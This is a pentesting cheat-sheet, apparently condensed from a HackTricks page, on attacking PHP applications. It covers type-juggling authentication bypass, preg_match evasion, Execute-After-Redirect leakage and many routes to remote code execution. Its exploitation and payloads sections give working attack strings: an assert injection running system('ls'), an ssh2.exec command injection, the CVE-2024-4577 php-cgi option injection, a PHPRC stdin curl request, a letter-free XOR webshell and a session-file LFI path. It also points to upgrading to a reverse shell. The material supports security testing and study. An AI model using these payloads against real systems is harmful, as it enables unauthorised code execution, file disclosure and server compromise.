# PHP Tricks — Type Juggling, preg_match Bypass, and Code Execution

`network-services-pentesting/pentesting-web/php-tricks-esp/README.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/README.md)

> PHP-specific weaknesses: loose-comparison/type-juggling auth bypass, preg_match blacklist evasion, Execute-After-Redirect leakage, and many paths to RCE via dangerous functions, env vars, config injection and letter-free webshells.

## Fire when you see (fingerprints)
- Cookies PHPSESSID, phpMyAdmin; session files in /var/lib/php/sessions, /var/lib/php5/, /tmp/sess_*
- Server/X-Powered-By: PHP; .php endpoints, phpinfo() output
- ssh2.so under /etc/php*/mods-available/ or FTP-accessible php8.1_conf/ (ssh2 extension present)
- Xdebug enabled in phpinfo()
- register_globals / register_argc_argv config footguns; Windows php-cgi.exe deployment (CVE-2024-4577)


## Detection
- Loose-comparison probes against auth: 'string'==0 (true ≤PHP7), magic 0e-prefixed numeric-string hashes compare equal, (int)'1abc'===(int)'1xyz'
- in_array() without strict third arg; strcmp()/strcasecmp() with array input (password[]=) returning null on legacy PHP
- preg_match newline bypass: send value with %0A so ^.* anchored blacklist only sees first line; multi-line JSON
- Static grep for sinks: exec, shell_exec, system, passthru, eval, popen, unserialize, include, file_put_contents, preg_replace with /e; track $_GET/$_POST/$_COOKIE into sinks
- display_errors=On exposes secrets; phpinfo discloses config/extensions


## Exploitation
- Type juggling auth bypass via == and in_array() and even === when values are cast before compare
- preg_match blacklist bypass: newline (%0A) trick, PCRE backtrack-limit SIGSEGV making preg_match return false (ReDoS → treated as no-match → SSTI/RCE)
- Execute-After-Redirect (EAR): header('Location:...') without die/exit still runs readfile($_GET[page]) → file disclosure
- Code exec sinks: system/`backtick`/shell_exec; RCE via eval(), assert() (≤PHP8), preg_replace /e (PHP5), usort() callback injection, create .htaccess handler remap
- RCE via env vars: PHPRC pointing at uploaded php.ini with auto_prepend_file; LD_PRELOAD; /dev/fd/0 stdin trick on FreeBSD; allow_url_include + data:// base64
- CVE-2024-4577 Windows php-cgi option injection: -d allow_url_include=1 -d auto_prepend_file=php://input via 0xAD→- substitution
- ssh2.exec:// stream wrapper RCE when ssh2 ext present and user input concatenated into fopen()/file_get_contents() target
- Letter/number-free webshells via octal, XOR ($_="`{{{"^"?<>/") and Perl-like incrementing to build $_GET[_]($_GET[__])


## Escalation
- File disclosure (EAR / path traversal) → read secrets/config
- preg_match ReDoS → reach SSTI → RCE
- auto_prepend_file persistence across requests (write to on-disk php.ini / Plesk config) for SAPIs loading that file
- Blind ssh2.exec RCE confirmed via ICMP/HTTP canary → upgrade to reverse shell; connection originates from target with injected account privileges


## Bypasses
- CSP/header bypass: exceed PHP input-count limits (>1000 GET/POST params or 20 files) to break header-setting logic; or fill body with error output before headers set so header() fails
- preg_match: %0A newline, oversized input hitting PCRE limits, backtrack-limit SIGSEGV
- WAF webshell bypass: PHP without letters/numbers (octal/XOR encoding)
- PHP sanitization brain-fuck: (1)->{system($_GET[chr(97)])}
- Bcrypt 72-byte truncation: inputs sharing first 72 bytes verify against same hash


## Payloads
```
?page=a','NeVeR') === false and system('ls') and strpos('a  (assert injection)
preg_replace("/a/e","phpinfo()","whatever")
payload = f"@dimariasimone on{'X'*500_001} {{system('id')}}"  (PCRE backtrack SIGSEGV → SSTI)
GET /download.php?format=ssh2.exec://yuri:mustang@127.0.0.1:22/ping%2010.10.14.6%20-c%201#
POST /test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input (CVE-2024-4577) with body <?php phpinfo();?>
curl 'http://t/?PHPRC=/dev/fd/0' --data-binary $'allow_url_include=1\nauto_prepend_file="data://text/plain;base64,..."'
comando=$_="`{{{"^"?<>/";${$_}[_](${$_}[__]); with ?_=system&__=cat+flag.php
../../../../../../tmp/sess_d1d531db62523df80e1153ada1d4b02e (session file LFI)
```


## Tools
- unphp.net (deobfuscate PHP)
- spaze/hashes (magic 0e hashes)
- htshells (malicious .htaccess collection)
- nqxcode/xdebug-exploit (Xdebug unauth RCE)
- gmapsapiscanner


## Notes
- PHP version matters: many classic type-juggling cases are true ≤PHP7 but false in PHP8; assert-string/preg_replace-/e removed in PHP7/8
- auto_prepend_file persistence affects only SAPIs that load the edited config; module PHP reads config at startup, CGI/CLI per invocation
- register_argc_argv=On lets ?--configPath=/x spoof CLI mode (Craft CMS RCE footgun)


## Diagrams to review (not in text)
- `../../../images/image (26).png` — Figure illustrating the preg_match PCRE ReDoS/backtracking concept; no caption — open to see the recursion/backtracking diagram the prose describes.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (26).png
- `../../../images/image (1085).png` — Screenshot showing the server throwing large errors so PHP fails to set headers (e.g. CSP not sent); illustrates the 'fill body before headers' bypass visually.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1085).png


## Related
- file-inclusion (LFI/RFI php wrappers)
- php-ssrf.md
- php-useful-functions-disable_functions-open_basedir-bypass
- php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md
- 9000-pentesting-fastcgi (request-level override)
- crypto/hashes (0e hash generation)
